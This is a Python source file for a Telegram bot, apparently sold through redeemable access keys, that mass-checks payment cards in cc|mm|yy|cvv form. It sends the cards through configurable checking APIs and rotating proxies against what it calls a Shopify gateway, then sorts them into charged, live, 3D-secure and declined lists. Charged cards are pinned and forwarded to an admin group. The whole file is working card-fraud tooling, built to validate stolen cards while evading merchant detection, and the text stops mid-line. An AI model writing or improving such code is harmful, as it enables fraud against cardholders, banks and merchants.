# main.py — FUN BOT
# Single-file Telegram CC checker. aiogram v3 + aiohttp. Render-ready.
# Deploy: web service, start command `python main.py`, env BOT_TOKEN=xxx

import asyncio
import aiohttp
import json
import os
import random
import re
import string
import time
import logging
from datetime import datetime
from pathlib import Path

from aiogram import Bot, Dispatcher, Router, F
from aiogram.types import (
    Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton,
    BufferedInputFile,
)
from aiogram.filters import Command
from aiogram.enums import ParseMode
from aiogram.client.default import DefaultBotProperties
from aiohttp import web

# ═══════════════════════════════════════════════════════════════
# CONFIG
# ═══════════════════════════════════════════════════════════════
logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(message)s")
log = logging.getLogger("funbot")

BOT_TOKEN       = os.environ.get("BOT_TOKEN", "").strip()
ADMIN_ID        = int(os.environ.get("ADMIN_ID", "8919487892"))
PORT            = int(os.environ.get("PORT", "8080"))
API_TIMEOUT     = int(os.environ.get("API_TIMEOUT", "90"))
CONCURRENCY     = int(os.environ.get("CONCURRENCY", "80"))
MAX_RETRIES     = int(os.environ.get("MAX_RETRIES", "6"))
PROXY_CHECK_URL = os.environ.get("PROXY_CHECK_URL", "http://ip-api.com/json/?fields=status,country,isp,query")
PROXY_TIMEOUT   = float(os.environ.get("PROXY_TIMEOUT", "8"))
PROXY_HQ_MS     = float(os.environ.get("PROXY_HQ_MS", "5.0"))

DATA_DIR = Path("data"); DATA_DIR.mkdir(exist_ok=True)
STATE_FILE = DATA_DIR / "state.json"

# ═══════════════════════════════════════════════════════════════
# STATE
# ═══════════════════════════════════════════════════════════════
DEFAULT_STATE = {
    "keys": {},            # key -> {"used": bool, "owner": id|None, "created": ts}
    "apis": [],            # ["https://...", ...]
    "proxies": [],         # raw
    "alive_proxies": [],   # validated HQ
    "welcome_image": None, # file_id
    "admin_gc": None,      # chat id
    "users": {},           # uid -> {"access": bool, "key": str|None, "username": str}
}

def load_state():
    if STATE_FILE.exists():
        try:
            s = json.loads(STATE_FILE.read_text())
            for k, v in DEFAULT_STATE.items():
                s.setdefault(k, v)
            return s
        except Exception:
            log.exception("state load failed")
    return {**DEFAULT_STATE}

def save_state():
    try:
        STATE_FILE.write_text(json.dumps(STATE, indent=2))
    except Exception:
        log.exception("state save failed")

STATE = load_state()
SESSIONS = {}   # uid -> {running, cancel, results, cards, chat_id, start, sid, ...}

# ═══════════════════════════════════════════════════════════════
# HELPERS
# ═══════════════════════════════════════════════════════════════
CARD_RE = re.compile(r"^(\d{15,16})\|(\d{2})\|(\d{2,4})\|(\d{3,4})$")

def is_admin(uid: int) -> bool:
    return uid == ADMIN_ID

def has_access(uid: int) -> bool:
    if is_admin(uid): return True
    return bool(STATE["users"].get(str(uid), {}).get("access"))

def gen_key() -> str:
    return "FUN-BOT-" + "".join(random.choices(string.ascii_uppercase + string.digits, k=8))

def gen_session_id() -> str:
    return "".join(random.choices(string.ascii_uppercase + string.digits, k=8))

def valid_card(line: str) -> bool:
    return bool(CARD_RE.match(line.strip()))

def proxy_url(p: str) -> str | None:
    p = p.strip()
    if not p: return None
    p = re.sub(r"^https?://", "", p)
    if "@" in p:
        auth, hp = p.rsplit("@", 1)
        if ":" not in hp: return None
        host, port = hp.rsplit(":", 1)
        return f"http://{auth}@{host}:{port}"
    parts = p.split(":")
    if len(parts) == 2:
        return f"http://{parts[0]}:{parts[1]}"
    if len(parts) == 4:
        return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
    return None

def proxy_display(p: str) -> str:
    parts = p.split(":")
    if len(parts) >= 2:
        return parts[0]  # host ip
    return p

# ═══════════════════════════════════════════════════════════════
# PROXY VALIDATION
# ═══════════════════════════════════════════════════════════════
async def validate_proxy(http: aiohttp.ClientSession, raw: str) -> dict | None:
    pu = proxy_url(raw)
    if not pu: return None
    t0 = time.time()
    try:
        async with http.get(PROXY_CHECK_URL, proxy=pu,
                            timeout=aiohttp.ClientTimeout(total=PROXY_TIMEOUT)) as r:
            if r.status != 200:
                return None
            data = await r.json(content_type=None)
            if data.get("status") != "success":
                return None
            elapsed = time.time() - t0
            if elapsed > PROXY_HQ_MS:
                return None  # too slow — filter out non-HQ
            return {
                "proxy": raw,
                "time": round(elapsed, 2),
                "country": data.get("country", ""),
                "isp": data.get("isp", ""),
                "ip": data.get("query", ""),
            }
    except Exception:
        return None

async def check_proxies_batch(raw_list: list[str]) -> dict:
    alive, dead = [], []
    sem = asyncio.Semaphore(200)
    async with aiohttp.ClientSession() as http:
        async def one(p):
            async with sem:
                r = await validate_proxy(http, p)
                if r: alive.append(p)
                else: dead.append(p)
        await asyncio.gather(*[one(p) for p in raw_list], return_exceptions=True)
    return {"alive": alive, "dead": dead}

# ═══════════════════════════════════════════════════════════════
# API CALL & RESPONSE PARSE
# ═══════════════════════════════════════════════════════════════
def get_field(data, keys, default=None):
    if not isinstance(data, dict): return default
    for k in keys:
        if k in data and data[k] not in (None, ""):
            v = data[k]
            return v
    for v in data.values():
        if isinstance(v, dict):
            r = get_field(v, keys, None)
            if r is not None: return r
    return default

def classify(resp: str) -> str:
    r = (resp or "").upper()
    if "ORDER_PLACED" in r or "ORDER_PLACED" == r: return "CHARGED"
    if "INSUFFICIENT_FUNDS" in r or "INSUFFICIENT" in r: return "LIVE"
    if "OTP_REQUIRED" in r or "3D" in r or "3DS" in r: return "3D"
    return "DECLINED"

def parse_response(data, card: str, proxy: str, elapsed: float) -> dict:
    if not isinstance(data, dict):
        return {"card": card, "response": "ERROR", "price": "?", "currency": "",
                "gateway": "", "category": "DECLINED", "proxy": proxy, "time": elapsed, "error": True}
    resp_raw = get_field(data, ["response", "status", "result", "message", "msg", "res"], "")
    price_raw = get_field(data, ["price", "amount", "amt"], "?")
    currency = get_field(data, ["currency", "curr"], "USD")
    gateway = get_field(data, ["gateway", "gtw", "gateway_name", "shop", "merchant"], "Shopify Payments")
    bin_num = get_field(data, ["bin", "card_bin"], card[:6])
    bank = get_field(data, ["bank", "bank_name"], "")
    brand = get_field(data, ["brand", "card_brand", "level", "card_level"], "")
    country = get_field(data, ["country", "card_country"], "")
    price = str(price_raw) if price_raw not in (None, "", "None", "null") else "?"
    resp_str = str(resp_raw).upper()
    return {
        "card": card,
        "response": resp_str,
        "price": price,
        "currency": currency,
        "gateway": gateway,
        "bin": bin_num,
        "bank": bank,
        "brand": brand,
        "country": country,
        "proxy": proxy,
        "time": round(elapsed, 2),
        "category": classify(resp_str),
        "error": False,
    }

async def call_api(http: aiohttp.ClientSession, card: str, proxy: str) -> dict | None:
    parts = card.split("|")
    if len(parts) != 4: return None
    cc, mm, yy, cvv = parts
    apis = list(STATE["apis"])
    if not apis:
        return {"card": card, "response": "NO_API", "price": "?", "currency": "",
                "gateway": "", "category": "DECLINED", "proxy": proxy, "time": 0, "error": True}
    random.shuffle(apis)
    t0 = time.time()
    for endpoint in apis:
        base = endpoint.rstrip("/")
        url = f"{base}/?{cc}|{mm}|{yy}|{cvv}&proxy={proxy}"
        try:
            async with http.get(url, timeout=aiohttp.ClientTimeout(total=API_TIMEOUT)) as r:
                if r.status == 200:
                    data = await r.json(content_type=None)
                    return parse_response(data, card, proxy, time.time() - t0)
        except asyncio.TimeoutError:
            continue
        except Exception as e:
            log.debug(f"api err {endpoint}: {e}")
            continue
    return {"card": card, "response": "ERROR", "price": "?", "currency": "",
            "gateway": "", "category": "DECLINED", "proxy": proxy,
            "time": time.time() - t0, "error": True}

# ═══════════════════════════════════════════════════════════════
# UI BUILDERS
# ═══════════════════════════════════════════════════════════════
def welcome_text() -> str:
    return (
        "🎁 <b>WELCOME TO FUN BOT</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "🦋 <i>Enjoy blazing speeds\n   smart retries, Accuracy</i>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "🖋 Dev ➡️ <b>Not found</b>"
    )

def welcome_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="👤 Profile", callback_data="menu_profile"),
         InlineKeyboardButton(text="🔍 Commands", callback_data="menu_commands")],
        [InlineKeyboardButton(text="⭐ Pricing", callback_data="menu_pricing")],
        [InlineKeyboardButton(text="🛡️ Dev", callback_data="menu_dev"),
         InlineKeyboardButton(text="💬 Support", callback_data="menu_support")],
        [InlineKeyboardButton(text="🛡️ Admin Panel", callback_data="admin_panel")],
        [InlineKeyboardButton(text="❌ Close", callback_data="close")],
    ])

def status_text(session: dict, status: str = "Processing") -> str:
    total = len(session["cards"])
    done = len(session["results"])
    results = list(session["results"].values())
    charged = sum(1 for r in results if r.get("category") == "CHARGED")
    live = sum(1 for r in results if r.get("category") == "LIVE")
    three = sum(1 for r in results if r.get("category") == "3D")
    declined = sum(1 for r in results if r.get("category") == "DECLINED")
    errors = sum(1 for r in results if r.get("error"))
    pct = int(done / total * 100) if total else 0
    elapsed = int(time.time() - session["start"])
    m, s = divmod(elapsed, 60)
    time_str = f"{m}m {s}s"
    emoji = "⚙️" if status == "Processing" else "✅"
    head = f"[ Status ➡️ {emoji} {status} ]"
    return (
        f"{head}\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"Gateway ➡️ ⚡ Shopify\n"
        f"Total ➡️ {done}/{total} ({pct}%)\n"
        f"◆ Hit Detected ⇨ {charged}\n"
        f"◉ Live Card ⇨ {live}\n"
        f"⛨ 3D Card ⇨ {three}\n"
        f"✕ Declined ⇨ {declined}\n"
        f"⚠️ Errors ⇨ {errors}\n"
        f"⏱ Time ⇨ {time_str}\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"🔍 User ⇨ <b>{session.get('username', 'Unknown')}</b>\n"
        f"💻 Dev ➡️ <b>Not found</b>"
    )

def status_kb(session: dict) -> InlineKeyboardMarkup:
    total = len(session["cards"])
    results = list(session["results"].values())
    charged = sum(1 for r in results if r.get("category") == "CHARGED")
    approved = charged + sum(1 for r in results if r.get("category") == "LIVE")
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text=f"👁 All ({total})", callback_data="sess_all")],
        [InlineKeyboardButton(text=f"✅ Charged ({charged})", callback_data="sess_charged"),
         InlineKeyboardButton(text=f"✅ Approved ({approved})", callback_data="sess_approved")],
        [InlineKeyboardButton(text="❌ Stop", callback_data="sess_stop")],
    ])

def card_status_text(r: dict, username: str) -> str:
    cat = r["category"]
    if cat == "CHARGED":
        head = "💎 <b>STATUS ➡️ Hit Detected</b>"
    elif cat == "LIVE":
        head = "✅ <b>STATUS ➡️ Live Card</b>"
    elif cat == "3D":
        head = "🔐 <b>STATUS ➡️ 3D Card</b>"
    else:
        head = "❌ <b>STATUS ➡️ Declined</b>"
    price_disp = f"{r['price']} {r['currency']}" if r["price"] != "?" else "N/A"
    quote = (
        f"🛡️ BIN: {r.get('bin') or 'N/A'}\n"
        f"🐱 Bank: {r.get('bank') or 'N/A'}\n"
        f"⚡ Brand: {r.get('brand') or 'N/A'}\n"
        f"✅ Country: {r.get('country') or 'N/A'}\n"
        f"⏱ Time ➡️ {r.get('time', 0)}s | 📶 Proxy ➡️ {proxy_display(r.get('proxy', ''))}"
    )
    body = (
        f"{head}\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"💳 Card ➡️ <code>{r['card']}</code>\n"
        f"📄 Response ➡️ <b>{r['response']}</b>\n"
        f"⚡ Gateway ➡️ <b>{r['gateway']} • ${price_disp}</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"<blockquote>{quote}</blockquote>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"🔍 By ➡️ <b>{username}</b> | 💎 Dev ➡️ <b>Not found</b>"
    )
    return body

def proxy_report_text(alive: int, dead: int, ok: bool) -> str:
    action = "✅ All healthy" if ok else "⚠️ Some dead"
    check = "✅" if ok else "⚠️"
    warn = "⚠️" if dead else "✅"
    return (
        f"🛡️ <b>Proxy Preflight</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"<blockquote>"
        f"◯ Alive ➔ {check} <b>{alive}</b>\n"
        f"◯ Dead ➔ {warn} <b>{dead}</b>\n"
        f"◯ Action ➔ {check} <b>{action}</b>"
        f"</blockquote>"
    )

# ═══════════════════════════════════════════════════════════════
# SESSION FILE BUILDERS
# ═══════════════════════════════════════════════════════════════
def fmt_card_line(r: dict) -> str:
    card = r["card"]
    resp = r["response"] or "UNKNOWN"
    gateway = r["gateway"]
    if r["price"] == "?":
        return f"{card} ➔ {resp} | Gtw: {gateway}"
    return f"{card} ➔ {resp} • {r['price']} {r['currency']} | Gtw: {gateway}"

def build_session_file(session: dict) -> str:
    sid = session["sid"]
    lines = [f"SESSION_{sid} CARDS", "=" * 50, ""]
    cats = [
        ("CHARGED", "💎 HIT DETECTED", "=" * 40),
        ("LIVE",    "✅ LIVE CARD",    "=" * 40),
        ("3D",      "🔐 3D CARD",      "=" * 40),
        ("DECLINED","❌ DECLINED CARDS","=" * 40),
    ]
    results = list(session["results"].values())
    for cat, header, sep in cats:
        group = [r for r in results if r.get("category") == cat]
        if not group: continue
        lines.append(header)
        lines.append(sep)
        for r in group:
            lines.append(fmt_card_line(r))
        lines.append("")
    return "\n".join(lines)

def build_sub_file(session: dict, cat: str) -> str:
    results = [r for r in session["results"].values() if r.get("category") == cat]
    return "\n".join(r["card"] for r in results) + ("\n" if results else "")

# ═══════════════════════════════════════════════════════════════
# CHECKER ENGINE
# ═══════════════════════════════════════════════════════════════
async def process_one(http, session, card, sem, proxy_list, bot, chat_id, username):
    async with sem:
        if session.get("cancel"): return
        proxy = random.choice(proxy_list)
        r = await call_api(http, card, proxy)
        if not r:
            return
        session["results"][card] = r
        # Update status every ~10 cards or by time
        now = time.time()
        if now - session.get("last_update", 0) > 3 or len(session["results"]) >= len(session["cards"]):
            session["last_update"] = now
            try:
                await bot.edit_message_text(
                    chat_id=chat_id,
                    message_id=session["status_msg_id"],
                    text=status_text(session, "Processing"),
                    reply_markup=status_kb(session),
                    parse_mode=ParseMode.HTML,
                )
            except Exception:
                pass
        # Immediate notification for resolved charged / live / 3d
        if r["category"] in ("CHARGED", "LIVE", "3D") and r["price"] != "?":
            try:
                msg = await bot.send_message(
                    chat_id=chat_id,
                    text=card_status_text(r, username),
                    parse_mode=ParseMode.HTML,
                )
                if r["category"] == "CHARGED":
                    try:
                        await bot.pin_chat_message(chat_id, msg.message_id, disable_notification=True)
                    except Exception:
                        pass
                    gc = STATE.get("admin_gc")
                    if gc:
                        try:
                            await bot.copy_message(int(gc), chat_id, msg.message_id)
                        except Exception:
                            pass
            except Exception:
                pass

async def run_mass_check(bot: Bot, user_id: int, chat_id: int, cards: list[str], reply_to: Message):
    if SESSIONS.get(user_id, {}).get("running"):
        await reply_to.reply("⚠️ Session already running. Send /stop to cancel.")
        return
    proxies = STATE.get("alive_proxies", [])
    if not proxies:
        await reply_to.reply("⚠️ No alive proxies. Add via /proxy and validate with /chkpxy.")
        return
    if not STATE.get("apis"):
        await reply_to.reply("⚠️ No API endpoints. Admin must add via /addapi.")
        return

    username = reply_to.from_user.username or reply_to.from_user.full_name or str(user_id)
    session = {
        "running": True,
        "cancel": False,
        "cards": cards,
        "results": {},
        "chat_id": chat_id,
        "user_id": user_id,
        "username": username,
        "start": time.time(),
        "sid": gen_session_id(),
        "last_update": 0,
    }
    SESSIONS[user_id] = session

    status_msg = await reply_to.reply(
        text=status_text(session, "Processing"),
        reply_markup=status_kb(session),
        parse_mode=ParseMode.HTML,
    )
    session["status_msg_id"] = status_msg.message_id

    try:
        sem = asyncio.Semaphore(CONCURRENCY)
        async with aiohttp.ClientSession() as http:
            pending = list(cards)
            for round_idx in range(MAX_RETRIES):
                if session["cancel"] or not pending:
                    break
                tasks = [process_one(http, session, c, sem, proxies, bot, chat_id, username)
                         for c in pending]
                await asyncio.gather(*tasks, return_exceptions=True)

                unknown = [c for c in pending
                           if session["results"].get(c, {}).get("price") == "?"]
                if not unknown:
                    break
                if len(unknown) == len(pending) and round_idx >= 1:
                    break  # no progress
                pending = unknown
                # small delay before retry round
                await asyncio.sleep(1)
    finally:
        session["running"] = False
        try:
            await bot.edit_message_text(
                chat_id=chat_id,
                message_id=session["status_msg_id"],
                text=status_text(session, "Completed"),
                reply_markup=status_kb(session),
                parse_mode=ParseMode.HTML,
            )
        except Exception:
            pass
        await finalize_session(bot, session)

async def finalize_session(bot: Bot, session: dict):
    chat_id = session["chat_id"]
    sid = session["sid"]

    # Session overview
    body = build_session_file(session).encode("utf-8")
    await bot.send_document(
        chat_id=chat_id,
        document=BufferedInputFile(body, filename=f"SESSION_{sid}_CARDS.txt"),
        caption=f"📄 <b>Session overview</b>",
        parse_mode=ParseMode.HTML,
    )

    # Sub-files
    charged = build_sub_file(session, "CHARGED")
    insufficient = build_sub_file(session, "LIVE")
    three_d = build_sub_file(session, "3D")
    declined = build_sub_file(session, "DECLINED")

    for name, content, emoji in [
        ("Charged.txt", charged, "💼"),
        ("Insufficient.txt", insufficient, "📥"),
        ("3D.txt", three_d, "🔐"),
        ("Declined.txt", declined, "📤"),
    ]:
        count = len([r for r in session["results"].values()
                     if {"Charged.txt": "CHARGED",
                         "Insufficient.txt": "LIVE",
                         "3D.txt": "3D",
                         "Declined.txt": "DECLINED"}[name] == r.get("category")])
        await bot.send_document(
            chat_id=chat_id,
            document=BufferedInputFile(content.encode("utf-8"), filename=name),
            caption=f"{emoji} <code>{name}</code> ➔ <b>{count}</b>",
            parse_mode=ParseMode.HTML,
        )

# ═══════════════════════════════════════════════════════════════
# BOT + ROUTER
# ═══════════════════════════════════════════════════════════════
bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp = Dispatcher()
router = Router()
dp.include_router(router)

# ─── USER COMMANDS ───────────────────────────────────────────
@router.message(Command("start"))
async def cmd_start(m: Message):
    uid = m.from_user.id
    STATE["users"].setdefault(str(uid), {"access": is_admin(uid), "key": None,
                                          "username": m.from_user.username or ""})
    save_state()
    img = STATE.get("welcome_image")
    if img:
        try:
            await m.answer_photo(photo=img, caption=welcome_text(), reply_markup=welcome_kb())
            return
        except Exception:
            pass
    await m.answer(welcome_text(), reply_markup=welcome_kb())

@router.message(Command("cmd"))
async def cmd_help(m: Message):
    if not has_access(m.from_user.id):
        await m.reply("❌ No access. Use /redeem &lt;key&gt; to get access.", parse_mode=ParseMode.HTML)
        return
    text = (
        "📖 <b>Commands</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "🔹 <code>/sh cc|mm|yy|cvv</code> — single CC check\n"
        "🔹 <code>/msh</code> — mass check (reply to .txt or send lines)\n"
        "🔹 <code>/proxy</code> — add proxies (one per line, reply to .txt or args)\n"
        "🔹 <code>/chkpxy</code> — validate &amp; keep live HQ proxies\n"
        "🔹 <code>/rmpxy</code> — wipe all proxies\n"
        "🔹 <code>/redeem &lt;key&gt;</code> — redeem access key\n"
        "🔹 <code>/stop</code> — stop running session\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "🖋 Dev ➡️ <b>Not found</b>"
    )
    await m.reply(text)

@router.message(Command("redeem"))
async def cmd_redeem(m: Message):
    args = m.text.split(maxsplit=1)
    if len(args) < 2:
        await m.reply("Usage: <code>/redeem FUN-BOT-XXXXXXXX</code>", parse_mode=ParseMode.HTML)
        return
    key = args[1].strip()
    kdata = STATE["keys"].get(key)
    if not kdata:
        await m.reply("❌ Invalid key.")
        return
    if kdata.get("used"):
        await m.reply("❌ Key already used.")
        return
    kdata["used"] = True
    kdata["owner"] = m.from_user.id
    uid = str(m.from_user.id)
    STATE["users"].setdefault(uid, {"access": False, "key": None, "username": ""})
    STATE["users"][uid]["access"] = True
    STATE["users"][uid]["key"] = key
    save_state()
    await m.reply("✅ Key redeemed. You now have access. Use /cmd.")

@router.message(Command("proxy"))
async def cmd_proxy(m: Message):
    uid = m.from_user.id
    if not has_access(uid):
        await m.reply("❌ No access.")
        return
    lines = []
    if m.reply_to_message and m.reply_to_message.document:
        try:
            file = await bot.get_file(m.reply_to_message.document.file_id)
            path = file.file_path
            content = await bot.download_file(path)
            lines = content.read().decode("utf-8", errors="ignore").splitlines()
        except Exception as e:
            await m.reply(f"❌ Failed to read file: {e}")
            return
    elif len(m.text.split(maxsplit=1)) > 1:
        lines = m.text.split(maxsplit=1)[1].splitlines()
    else:
        await m.reply("Send proxies one per line, or reply to a .txt file.")
        return
    proxies = [p.strip() for p in lines if p.strip()]
    if not proxies:
        await m.reply("❌ No proxies found.")
        return
    STATE["proxies"] = proxies
    save_state()
    await m.reply(f"📥 Saved <b>{len(proxies)}</b> proxies. Run /chkpxy to validate.")
    # Preflight in background
    asyncio.create_task(proxy_preflight_and_report(bot, m.chat.id, proxies))

async def proxy_preflight_and_report(bot: Bot, chat_id: int, proxies: list[str]):
    try:
        result = await check_proxies_batch(proxies)
        alive = result["alive"]
        dead = result["dead"]
        STATE["alive_proxies"] = alive
        save_state()
        await bot.send_message(
            chat_id=chat_id,
            text=proxy_report_text(len(alive), len(dead), dead == 0),
            parse_mode=ParseMode.HTML,
        )
    except Exception:
        log.exception("preflight failed")

@router.message(Command("chkpxy"))
async def cmd_chkpxy(m: Message):
    if not has_access(m.from_user.id):
        await m.reply("❌ No access.")
        return
    if not STATE["proxies"]:
        await m.reply("❌ No proxies stored.")
        return
    await m.reply("🛡️ Checking proxies...")
    await proxy_preflight_and_report(bot, m.chat.id, STATE["proxies"])

@router.message(Command("rmpxy"))
async def cmd_rmpxy(m: Message):
    if not has_access(m.from_user.id):
        await m.reply("❌ No access.")
        return
    STATE["proxies"] = []
    STATE["alive_proxies"] = []
    save_state()
    await m.reply("🗑 All proxies removed.")

@router.message(Command("stop"))
async def cmd_stop(m: Message):
    sess = SESSIONS.get(m.from_user.id)
    if sess and sess.get("running"):
        sess["cancel"] = True
        await m.reply("🛑 Stopping session...")
    else:
        await m.reply("Nothing running.")

# ─── SINGLE CHECK ────────────────────────────────────────────
@router.message(Command("sh"))
async def cmd_sh(m: Message):
    if not has_access(m.from_user.id):
        await m.reply("❌ No access.")
        return
    args = m.text.split(maxsplit=1)
    if len(args) < 2:
        await m.reply("Usage: <code>/sh cc|mm|yy|cvv</code>")
        return
    card = args[1].strip()
    if not valid_card(card):
        await m.reply("❌ Invalid card format.")
        return
    await run_mass_check(bot, m.from_user.id, m.chat.id, [card], m)

# ─── MASS CHECK ──────────────────────────────────────────────
@router.message(Command("msh"))
async def cmd_msh(m: Message):
    if not has_access(m.from_user.id):
        await m.reply("❌ No access.")
        return
    lines = []
    if m.reply_to_message and m.reply_to_message.document:
        try:
            file = await bot.get_file(m.reply_to_message.document.file_id)
            content = await bot.download_file(file.file_path)
            lines = content.read().decode("utf-8", errors="ignore").splitlines()
        except Exception as e:
            await m.reply(f"❌ Failed to read file: {e}")
            return
    elif len(m.text.split(maxsplit=1)) > 1:
        lines = m.text.split(maxsplit=1)[1].splitlines()
    else:
        await m.reply("Send cards one per line, or reply to a .txt file.")
        return
    cards = [l.strip() for l in lines if valid_card(l.strip())]
    if not cards:
        await m.reply("❌ No valid cards found.")
        return
    await run_mass_check(bot, m.from_user.id, m.chat.id, cards, m)

# ─── ADMIN COMMANDS (silent for non-admin) ───────────────────
@router.message(Command("panel"))
async def cmd_panel(m: Message):
    if not is_admin(m.from_user.id): return
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔑 Gen Key", callback_data="admin_genkey"),
         InlineKeyboardButton(text="📋 List Keys", callback_data="admin_listkeys")],
        [InlineKeyboardButton(text="🌐 Add API", callback_data="admin_addapi"),
         InlineKeyboardButton(text="📋 List APIs", callback_data="admin_listapis")],
        [InlineKeyboardButton(text="🚀 Set Admin GC", callback_data="admin_setgc"),
         InlineKeyboardButton(text="🖼 Set Image", callback_data="admin_setimage")],
        [InlineKeyboardButton(text="👥 Users", callback_data="admin_users")],
        [InlineKeyboardButton(text="❌ Close", callback_data="close")],
    ])
    await m.answer("🛡️ <b>Admin Panel</b>", reply_markup=kb)

@router.message(Command("genkey"))
async def cmd_genkey(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    count = 1
    if len(args) > 1 and args[1].isdigit():
        count = min(int(args[1]), 50)
    keys = []
    for _ in range(count):
        k = gen_key()
        STATE["keys"][k] = {"used": False, "owner": None, "created": int(time.time())}
        keys.append(k)
    save_state()
    out = "\n".join(f"<code>{k}</code>" for k in keys)
    await m.reply(f"🔑 <b>Generated {count} key(s)</b>\n{out}")

@router.message(Command("addapi"))
async def cmd_addapi(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2:
        await m.reply("Usage: <code>/addapi https://endpoint.url/</code>")
        return
    url = args[1].strip()
    if url not in STATE["apis"]:
        STATE["apis"].append(url)
        save_state()
    await m.reply(f"✅ API added. Total: <b>{len(STATE['apis'])}</b>")

@router.message(Command("api"))
async def cmd_api(m: Message):
    if not is_admin(m.from_user.id): return
    if not STATE["apis"]:
        await m.reply("No APIs.")
        return
    lines = [f"{i+1}. <code>{u}</code>" for i, u in enumerate(STATE["apis"])]
    await m.reply("🌐 <b>API Endpoints</b>\n" + "\n".join(lines))

@router.message(Command("rmapi"))
async def cmd_rmapi(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2:
        await m.reply("Usage: <code>/rmapi &lt;index or url&gt;</code>")
        return
    arg = args[1].strip()
    if arg.isdigit():
        idx = int(arg) - 1
        if 0 <= idx < len(STATE["apis"]):
            removed = STATE["apis"].pop(idx)
            save_state()
            await m.reply(f"🗑 Removed <code>{removed}</code>")
        else:
            await m.reply("❌ Index out of range.")
    else:
        if arg in STATE["apis"]:
            STATE["apis"].remove(arg)
            save_state()
            await m.reply(f"🗑 Removed <code>{arg}</code>")
        else:
            await m.reply("❌ URL not found.")

@router.message(Command("laudapromax"))
async def cmd_gc(m: Message):
    if not is_admin(m.from_user.id): return
    args = m.text.split(maxsplit=1)
    if len(args) < 2:
        await m.reply("Usage: <code>/laudapromax -100xxxxxxxxxx</code>")
        return
    try:
        gc_id = int(args[1].strip())
    except ValueError:
        await m.reply("❌ Invalid chat id.")
        return
    STATE["admin_gc"] = gc_id
    save_state()
    await m.reply(f"✅ Admin GC set: <code>{gc_id}</code>")

@router.message(Command("setimage"))
async def cmd_setimage(m: Message):
    if not is_admin(m.from_user.id): return
    if not m.reply_to_message or not m.reply_to_message.photo:
        await m.reply("Reply to a photo with /setimage")
        return
    photo = m.reply_to_message.photo[-1].file_id
    STATE["welcome_image"] = photo
    save_state()
    await m.reply("✅ Welcome image set.")

@router.message(Command("rmimage"))
async def cmd_rmimage(m: Message):
    if not is_admin(m.from_user.id): return
    STATE["welcome_image"] = None
    save_state()
    await m.reply("🗑 Welcome image removed.")

@router.message(Command("users"))
async def cmd_users(m: Message):
    if not is_admin(m.from_user.id): return
    users = STATE.get("users", {})
    if not users:
        await m.reply("No users.")
        return
    lines = []
    for uid, info in users.items():
        lines.append(f"<code>{uid}</code> — access={info.get('access')} — @{info.get('username','')}")
    await m.reply("👥 <b>Users</b>\n" + "\n".join(lines[:50]))

# ─── CALLBACKS ───────────────────────────────────────────────
@router.callback_query(F.data == "menu_profile")
async def cb_profile(c: CallbackQuery):
    uid = c.from_user.id
    info = STATE["users"].get(str(uid), {})
    text = (
        "👤 <b>Profile</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        f"🆔 ID: <code>{uid}</code>\n"
        f"🔑 Access: <b>{'✅ Yes' if info.get('access') else '❌ No'}</b>\n"
        f"🗝 Key: <code>{info.get('key') or '—'}</code>\n"
        f"📡 Proxies saved: <b>{len(STATE.get('proxies', []))}</b>\n"
        f"🔧 APIs available: <b>{len(STATE.get('apis', []))}</b>"
    )
    await c.message.edit_text(text, reply_markup=InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔙 Back", callback_data="menu_back")]
    ]))
    await c.answer()

@router.callback_query(F.data == "menu_commands")
async def cb_commands(c: CallbackQuery):
    text = (
        "📖 <b>Commands</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "🔹 /cmd — list all commands\n"
        "🔹 /sh cc|mm|yy|cvv — single CC\n"
        "🔹 /msh — mass check\n"
        "🔹 /proxy — add proxies\n"
        "🔹 /chkpxy — validate proxies\n"
        "🔹 /rmpxy — remove all proxies\n"
        "🔹 /redeem &lt;key&gt; — redeem access\n"
        "🔹 /stop — stop running session"
    )
    await c.message.edit_text(text, reply_markup=InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔙 Back", callback_data="menu_back")]
    ]))
    await c.answer()

@router.callback_query(F.data == "menu_pricing")
async def cb_pricing(c: CallbackQuery):
    text = (
        "⭐ <b>Pricing</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "📦 Contact admin for plans.\n"
        "🖋 Dev ➡️ <b>Not found</b>"
    )
    await c.message.edit_text(text, reply_markup=InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔙 Back", callback_data="menu_back")]
    ]))
    await c.answer()

@router.callback_query(F.data == "menu_dev")
async def cb_dev(c: CallbackQuery):
    await c.message.edit_text(
        "🛡️ <b>Dev</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━\n"
        "<i>Not found.</i>",
        reply_markup=InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="🔙 Back", callback_data="menu_back")]
        ]),
    )
    await c.answer()

@router.callback_query(F.data == "menu_support")
async def cb_support(c: CallbackQuery):
    await c.message.edit_text(
        "💬 <b>Support</b>\n"
